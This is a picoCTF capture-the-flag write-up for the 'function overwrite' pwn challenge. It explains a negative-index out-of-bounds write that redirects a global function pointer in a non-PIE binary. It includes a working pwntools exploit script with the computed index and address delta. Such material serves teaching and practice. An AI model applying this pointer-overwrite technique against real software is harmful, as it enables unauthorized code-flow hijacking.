---
title: "function overwrite"
date: 2026-12-28
platform: "picoCTF"
category: "pwn"
difficulty: "Hard"
points: 80
arch: "x86"
format: "ELF"
time: "1.5 hr"
minutes: 90
tags: ["out-of-bounds write", "global overwrite", "negative index"]
class: ["Buffer overflow"]
---
`file vuln`
![screenshot](/img/crackmes/function-overwrite/503d0ee853de10a78904d3c1891debc8.png)

`checksec vuln`
![screenshot](/img/crackmes/function-overwrite/0b3d1d7e0d7ad45fe76fce82136b1ea3.png)

Here is what the program outputs:
![screenshot](/img/crackmes/function-overwrite/e0f1543c3c9ebbd3f4f0f40c976e818a.png)

So, first we have to send some type of story that tells whether or not we are a `1337`, then we have to send two numbers and as the program asks to keep the first one below 10

Opening the program in ghidra, the program like any other opens up in `main`, then calls `vuln()`, and `vuln()` looks like this:

![screenshot](/img/crackmes/function-overwrite/8ba3e98281f97f8727b69d98b7c6c394.png)

it takes our input into a 128 byte buffer, then , when calculateInput is less than 10, that line adds local_94 to the integer stored at index calculateInput in the fun array. It is the low-level pointer equivalent of fun[calculateInput] += local_94;, where multiplying by 4 accounts for each 4-byte int in memory.

But also, since the first number is ONLY checked `< 10` that means we can send in any negative number we want

The 128 input is bounded by `%127s` as well, so we cannot overwrite it

there are also 2 other functions that check and see whether or not we pass to be able to get the `flag` from the challenge

the first one is an easy checker which calculates our story score and checks whether it's 1337 or not
![screenshot](/img/crackmes/function-overwrite/ebc82b2139c7a0e7bb9e4b4b1748e799.png)

then there is also a hard checker which does the same as an easy checker but here it checks if our story score is `13371337` 

I also installed the source code which was provided to us in the binary challenge description to verify that everything that I derived from ghidra is actually what happens during execution:

and so here is the easy checker:
![screenshot](/img/crackmes/function-overwrite/1b609ac1ab3a9698e64d88e79d9a9041.png)

and here is the hard checker:
![screenshot](/img/crackmes/function-overwrite/50a47fea0fccae552b004814de97107d.png)

and also the complicated looking check between num1 and num2 earlier looks like this in the source code:
![screenshot](/img/crackmes/function-overwrite/51702f147cb2f7372a1c81732a928969.png)

But now to start actually pwn'ing this challenge

The hard checker wants 13371337. Input is 128 bytes, max ASCII is 255, so you can never reach it. Easy checker only wants 1337, totally doable.

The bug:

![screenshot](/img/crackmes/function-overwrite/51702f147cb2f7372a1c81732a928969.png)

num1 is the index into fun, and it adds num2 there. Nothing stops a negative index, so you can write before the array.

Find fun and check with info var in pwndbg:

```bash
0x0804c060  fun
0x0804c034  check
```

Offset is 0x2C = 44 bytes. fun is an int array (4 bytes/slot), check is below it, so the index is -44/4 = -11.

check points at hard_checker. I want easy_checker:

![screenshot](/img/crackmes/function-overwrite/50a47fea0fccae552b004814de97107d.png)

0x804936e - 0x8049238 = 0x136 = 310.

The write is +=, not overwrite. So I don't drop the address in — check already holds hard_checker, and both functions are in the same binary, so adding 310 lands on easy_checker.

Story needs to score 1337. `aaaaaaaaaaaaaL` works (13×a = 1261, L = 76).

```python
from pwn import *
elf = ELF('/home/sin/Downloads/overwrite/vuln')
p = process(elf.path)

index = (elf.sym['check'] - elf.sym['fun']) // 4
delta = elf.sym['easy_checker'] - elf.sym['hard_checker']
p.sendlineafter(b' >> ', b'aaaaaaaaaaaaaL')
p.sendline(str(index).encode())
p.sendline(str(delta).encode())
p.interactive()
```

![screenshot](/img/crackmes/function-overwrite/459632758823f115ff0789d8ad11fee9.png)

and here it is on the remote connection:

![screenshot](/img/crackmes/function-overwrite/5a4ccc61433581463b77ce990064c691.png)



But to summarize, why does this even work? In short, an unchecked array write becomes a write anywhere the globals live. `score[]` and `check` are both globals in `.bss/.data`. There is also no PIE, so the addresses never change, they are fixed. So this "write ouf of bounds" becomes a simple "write at a known fixed address", and "check" is just one of those addresses
